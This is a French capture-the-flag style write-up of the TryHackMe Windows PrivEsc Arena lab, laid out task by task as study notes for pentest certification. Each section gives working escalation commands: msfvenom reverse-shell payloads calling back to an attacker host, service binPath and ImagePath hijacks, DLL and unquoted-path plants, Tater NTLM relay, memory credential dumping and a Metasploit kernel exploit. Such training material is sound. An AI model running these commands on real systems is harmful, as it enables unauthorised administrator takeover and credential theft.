# TryHackMe - Windows PrivEsc Arena - Write-up

## Informations générales

- **Plateforme** : TryHackMe [page:3]
- **Room** : [Windows PrivEsc Arena](https://tryhackme.com/room/windowsprivescarena) [page:3]
- **Difficulté** : Medium [page:2][page:3]
- **Type** : Guided room / labo orienté pratique [page:2]
- **OS cible** : Windows 7 vulnérable [page:1][page:3]
- **Accès initial** : RDP ouvert sur le port 3389 avec `user:password321` [page:1][page:3]
- **Compte admin fourni pour certaines actions** : `TCM:Hacker123` [page:1][page:3]
- **Emplacement des outils** : `C:\Users\user\Desktop\Tools` [page:1][page:3]

## Contexte

Cette room apprend plusieurs techniques classiques d'élévation de privilèges Windows, notamment les faiblesses de registre, les services mal configurés, le DLL hijacking, les chemins non quotés, l'extraction de mots de passe et certains kernel exploits. Le labo a été construit à partir du workshop de Sagi Shahar et a aussi été utilisé dans le cours Windows Privilege Escalation de The Cyber Mentor. [page:1][page:3]

Pour ton usage Obsidian, ce write-up est structuré par tâche avec les commandes importantes, le principe d'exploitation et les points à retenir. Certaines tâches demandent simplement de cliquer sur **Completed**, donc il n'y a pas toujours de flag textuel à renseigner. [page:2][page:3]

## Connexion initiale

### Accès RDP

```bash
xfreerdp /u:user /p:password321 /cert:ignore /v:TARGET_IP
```

Une autre commande vue dans un walkthrough utilise `rdesktop TARGET_IP:3389 -u user -p password321`. Les deux approches servent au même objectif : obtenir un accès initial sur la VM Windows. [page:2]

### Enumération initiale

```cmd
net user
```

La question de la room demande d'identifier l'autre utilisateur non par défaut de la machine. Les sources récupérées indiquent que cet autre utilisateur est **TCM**, ce qui correspond aussi au compte administrateur fourni dans l'énoncé. [page:1][page:3]

**Réponse Task 2** : `TCM` [page:1][page:3]

## Task 3 - Registry Escalation - Autorun

Le principe consiste à repérer un programme lancé automatiquement à la connexion et à vérifier si l'utilisateur courant peut le modifier. La room indique que l'entrée Autorun pointe vers `C:\Program Files\Autorun Program\program.exe` et que le groupe **Everyone** dispose de `FILE_ALL_ACCESS` sur ce binaire. [page:1][page:3]

### Détection

```cmd
C:\Users\User\Desktop\Tools\Autoruns\Autoruns64.exe
C:\Users\User\Desktop\Tools\Accesschk\accesschk64.exe -wvu "C:\Program Files\Autorun Program"
```

### Exploitation

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=KALI_IP -f exe -o program.exe
```

```cmd
copy program.exe "C:\Program Files\Autorun Program\program.exe"
```

Après remplacement du binaire, il faut provoquer la connexion d'un administrateur pour récupérer un shell avec ses privilèges. Un walkthrough montre ensuite un `getuid` renvoyant `TCM-PC\TCM`, ce qui confirme l'élévation. [page:2]

## Task 4 - Registry Escalation - AlwaysInstallElevated

Si les clés `HKLM` et `HKCU` ont `AlwaysInstallElevated` à `1`, un utilisateur non privilégié peut installer un package MSI avec des droits élevés. C'est une mauvaise configuration classique de Windows Installer. [page:1][page:3]

### Détection

```cmd
reg query HKLM\Software\Policies\Microsoft\Windows\Installer
reg query HKCU\Software\Policies\Microsoft\Windows\Installer
```

### Exploitation

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=KALI_IP -f msi -o setup.msi
```

```cmd
msiexec /quiet /qn /i C:\Temp\setup.msi
```

Une fois le MSI lancé, la room valide la compromission par l'ouverture d'un shell. Cette technique est à retenir, car elle apparaît encore dans des environnements de labo et parfois dans des parcs mal durcis. [page:1][page:3]

## Task 5 - Service Escalation - Registry

Ici, la faiblesse se situe dans les permissions sur la clé de registre du service `regsvc`. La room précise qu'un utilisateur interactif dispose d'un contrôle suffisant pour modifier l'`ImagePath` du service. [page:2][page:3]

### Détection

```powershell
Get-Acl -Path hklm:\System\CurrentControlSet\services\regsvc | fl
```

### Préparation du payload

```c
cmd.exe /k net localgroup administrators user /add
```

```bash
x86_64-w64-mingw32-gcc windows_service.c -o x.exe
```

### Exploitation

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\services\regsvc /v ImagePath /t REG_EXPAND_SZ /d c:\temp\x.exe /f
sc start regsvc
net localgroup administrators
```

Le résultat attendu est l'ajout de l'utilisateur `user` dans le groupe local **Administrators**. Le walkthrough confirme que la commande `reg add` puis le démarrage du service fonctionnent correctement. [page:2][page:3]

## Task 6 - Service Escalation - Executable Files

Le service `filepermsvc` utilise un exécutable modifiable par des utilisateurs trop larges. La room indique que **Everyone** a `FILE_ALL_ACCESS` sur `filepermservice.exe`, ce qui permet un remplacement direct du binaire. [page:3]

### Détection

```cmd
C:\Users\User\Desktop\Tools\Accesschk\accesschk64.exe -wvu "C:\Program Files\File Permissions Service"
```

### Exploitation

```cmd
copy /y c:\Temp\x.exe "c:\Program Files\File Permissions Service\filepermservice.exe"
sc start filepermsvc
net localgroup administrators
```

C'est une mauvaise permission très classique sur les services Windows. En pentest, ce point doit être vérifié rapidement avec `accesschk`, `icacls` ou `PowerUp`. [page:3]

## Task 7 - Privilege Escalation - Startup Applications

Le dossier de démarrage est accessible en écriture pour des utilisateurs standards. La room montre que `BUILTIN\Users` a `(F)` sur `C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup`, ce qui permet de déposer un binaire malveillant. [page:2][page:3]

### Détection

```cmd
icacls.exe "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"
```

### Exploitation

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=KALI_IP -f exe -o x.exe
```

```cmd
copy x.exe "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\x.exe"
```

Après dépôt, il faut attendre la connexion d'un administrateur. Le walkthrough récupéré indique ensuite un `getuid` montrant `User-PC\Admin`, ce qui confirme l'exécution avec un contexte privilégié. [page:2][page:3]

## Task 8 - Service Escalation - DLL Hijacking

Cette étape utilise **Process Monitor** pour identifier une DLL recherchée mais absente. La room précise que le service `dllsvc` tente de charger `C:\Temp\hijackme.dll` et que `C:\Temp` est un emplacement inscriptible. [page:3]

### Détection

1. Ouvrir `Procmon.exe` en administrateur. [page:3]
2. Filtrer sur `Process Name is dllhijackservice.exe`. [page:3]
3. Filtrer sur `Result is NAME NOT FOUND`. [page:3]
4. Lancer le service avec `sc start dllsvc`. [page:3]

### Préparation de la DLL

```c
cmd.exe /k net localgroup administrators user /add
```

```bash
x86_64-w64-mingw32-gcc windows_dll.c -shared -o hijackme.dll
```

### Exploitation

```cmd
copy hijackme.dll C:\Temp\hijackme.dll
sc stop dllsvc & sc start dllsvc
net localgroup administrators
```

Le service charge alors la DLL placée dans un chemin inscriptible, ce qui entraîne l'exécution de la commande embarquée. C'est un bon rappel sur l'ordre de recherche des DLL et la nécessité de surveiller les `NAME NOT FOUND` dans Procmon. [page:3]

## Task 9 - Service Escalation - binPath

Le service `daclsvc` est modifiable parce que l'utilisateur dispose de `SERVICE_CHANGE_CONFIG`. Cela permet de changer son `binPath` pour lancer une commande arbitraire au démarrage du service. [page:2][page:3]

### Détection

```cmd
C:\Users\User\Desktop\Tools\Accesschk\accesschk64.exe -wuvc daclsvc
```

### Exploitation

```cmd
sc config daclsvc binpath= "net localgroup administrators user /add"
sc start daclsvc
net localgroup administrators
```

Cette technique est l'une des plus rapides à valider lorsqu'un service faible est trouvé. Il faut toujours tester les permissions `SERVICE_CHANGE_CONFIG`, `SERVICE_START` et les ACL associées. [page:2][page:3]

## Task 10 - Service Escalation - Unquoted Service Paths

Le service `unquotedsvc` possède un `BINARY_PATH_NAME` non entouré de guillemets. Comme le chemin contient des espaces, Windows peut tenter d'exécuter un binaire intermédiaire contrôlé par l'attaquant. [page:2][page:3]

### Détection

```cmd
sc qc unquotedsvc
```

Le chemin vu dans les sources est `C:\Program Files\Unquoted Path Service\Common Files\unquotedpathservice.exe`. Sans guillemets, Windows peut essayer `C:\Program Files\Unquoted Path Service\Common.exe` si ce fichier existe. [page:2][page:3]

### Exploitation

```bash
msfvenom -p windows/exec CMD='net localgroup administrators user /add' -f exe-service -o common.exe
```

```cmd
copy common.exe "C:\Program Files\Unquoted Path Service\Common.exe"
sc start unquotedsvc
net localgroup administrators
```

Cette technique fonctionne uniquement si le chemin intermédiaire est accessible en écriture. C'est un classique à vérifier après l'énumération des services. [page:2][page:3]

## Task 11 - Potato Escalation - Hot Potato

Cette tâche exploite une technique de relais NTLM locale via WPAD à l'aide du script **Tater.ps1**. Le but est de faire exécuter une commande privilégiée qui ajoute `user` au groupe des administrateurs locaux. [page:2][page:3]

### Exploitation

```powershell
powershell.exe -nop -ep bypass
Import-Module C:\Users\User\Desktop\Tools\Tater\Tater.ps1
Invoke-Tater -Trigger 1 -Command "net localgroup administrators user /add"
net localgroup administrators
```

Le walkthrough détaillé montre l'enchaînement WPAD spoofing, HTTP to SMB relay et la création/suppression d'un service temporaire, avant de confirmer le succès de l'ajout au groupe Administrators. [page:2]

## Task 12 - Password Mining - Configuration Files

La room exploite un fichier `Unattend.xml` contenant un mot de passe encodé en Base64. Ce type de fichier est souvent oublié après le déploiement automatisé de systèmes Windows. [page:2][page:3]

### Lecture du fichier

```cmd
notepad C:\Windows\Panther\Unattend.xml
```

### Décodage

```bash
echo cGFzc3dvcmQxMjM= | base64 -d
```

Le mot de passe en clair récupéré est **password123**. Le walkthrough GitBook montre explicitement la chaîne Base64 `cGFzc3dvcmQxMjM=` puis son décodage. [page:2]

**Réponse Task 12** : `password123` [page:2]

## Task 13 - Password Mining - Memory

Cette partie montre qu'il est possible d'extraire des identifiants depuis la mémoire d'un processus, ici Internet Explorer. La room fait capturer une authentification HTTP Basic, puis demande d'analyser le dump mémoire généré par `iexplore.exe`. [page:3]

### Capture côté Kali

```bash
msfconsole
use auxiliary/server/capture/http_basic
set uripath x
run
```

### Dump côté Windows

1. Ouvrir Internet Explorer et visiter `http://KALI_IP/x`. [page:3]
2. Ouvrir le gestionnaire de tâches. [page:3]
3. Clic droit sur `iexplore.exe` puis **Create Dump File**. [page:3]

### Analyse du dump

```bash
strings /root/Desktop/iexplore.DMP | grep "Authorization: Basic"
echo -ne BASE64_STRING | base64 -d
```

Le but est de retrouver les credentials capturés dans la mémoire du processus. Cette technique illustre bien qu'une compromission locale peut exposer des secrets sans avoir besoin d'accéder directement à des fichiers de configuration. [page:3]

## Task 14 - Privilege Escalation - Kernel Exploits

La dernière partie consiste à obtenir un shell meterpreter puis à utiliser `local_exploit_suggester` pour identifier un exploit local adapté à la machine. Les sources indiquent plusieurs pistes possibles, dont `ms16_014_wmi_recv_notif`, et un walkthrough GitBook affiche aussi plusieurs exploits détectés comme potentiellement vulnérables. [page:2][page:3]

### Établir le shell

```bash
msfconsole
use multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set lhost KALI_IP
run
```

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp lhost=KALI_IP -f exe > shell.exe
```

### Suggestion et exploitation

```text
run post/multi/recon/local_exploit_suggester
use exploit/windows/local/ms16_014_wmi_recv_notif
set SESSION <id>
set LPORT 5555
set LHOST KALI_IP
run
```

La room recommande explicitement `ms16_014_wmi_recv_notif` comme piste d'exploitation locale. Le GitBook indique aussi d'autres vecteurs possibles, ce qui rappelle qu'en pratique la phase de validation est essentielle avant de lancer un exploit noyau. [page:2][page:3]

## Tableau récapitulatif

| Task | Technique | Élément clé |
|---|---|---|
| 2 | Enumération initiale | Utilisateur non par défaut : `TCM` [page:1][page:3] |
| 3 | Autorun | `program.exe` modifiable par `Everyone` [page:1][page:3] |
| 4 | AlwaysInstallElevated | `HKLM` + `HKCU` à `1` [page:1][page:3] |
| 5 | Service Registry | `ImagePath` de `regsvc` modifiable [page:2][page:3] |
| 6 | Service Executable | `filepermservice.exe` writable [page:3] |
| 7 | Startup Apps | Dossier Startup writable [page:2][page:3] |
| 8 | DLL Hijacking | DLL manquante : `C:\Temp\hijackme.dll` [page:3] |
| 9 | binPath | `SERVICE_CHANGE_CONFIG` sur `daclsvc` [page:2][page:3] |
| 10 | Unquoted Path | `unquotedsvc` sans guillemets [page:2][page:3] |
| 11 | Hot Potato | `Invoke-Tater` pour ajout aux admins [page:2][page:3] |
| 12 | Config Files | Mot de passe clair : `password123` [page:2][page:3] |
| 13 | Memory Dump | Credentials récupérés depuis `iexplore.DMP` [page:3] |
| 14 | Kernel Exploit | Suggestion d'exploit local via Metasploit [page:2][page:3] |

## Méthodologie à retenir

Cette room est très utile pour construire une checklist Windows PrivEsc orientée **OSCP/PJPT** : services, registre, tâches de démarrage, DLL hijacking, mots de passe en clair, mémoire, puis exploitation locale du noyau. Elle couvre à la fois l'énumération manuelle, l'usage de Sysinternals, Metasploit et quelques réflexes indispensables de validation. [page:1][page:2][page:3]

Pour ton profil pentest, les sections les plus rentables à mémoriser sont `AlwaysInstallElevated`, `unquoted service paths`, `SERVICE_CHANGE_CONFIG`, les exécutables de services modifiables, les secrets dans `Unattend.xml` et la recherche de DLL manquantes avec Procmon. Ce sont des patterns que tu retrouveras souvent dans les labs Windows, les examens et certains environnements réels mal durcis. [page:1][page:2][page:3]

## Notes Obsidian

- **Tags** : `#TryHackMe` `#Windows` `#PrivEsc` `#WindowsPrivEsc` `#OSCP` `#PJPT` `#RedTeam` `#Pentest`
- **Compétences travaillées** : énumération Windows, ACL services, registre, DLL hijacking, secrets en configuration, mémoire, exploitation locale. [page:1][page:3]
- **À revoir** : Process Monitor, AccessChk, `sc qc`, `sc config`, `icacls`, `msiexec`, `Tater.ps1`, `local_exploit_suggester`. [page:2][page:3]
- **Room complémentaire** : la room recommande aussi **Steel Mountain** pour continuer la pratique sur les chemins de service non quotés. [page:3]
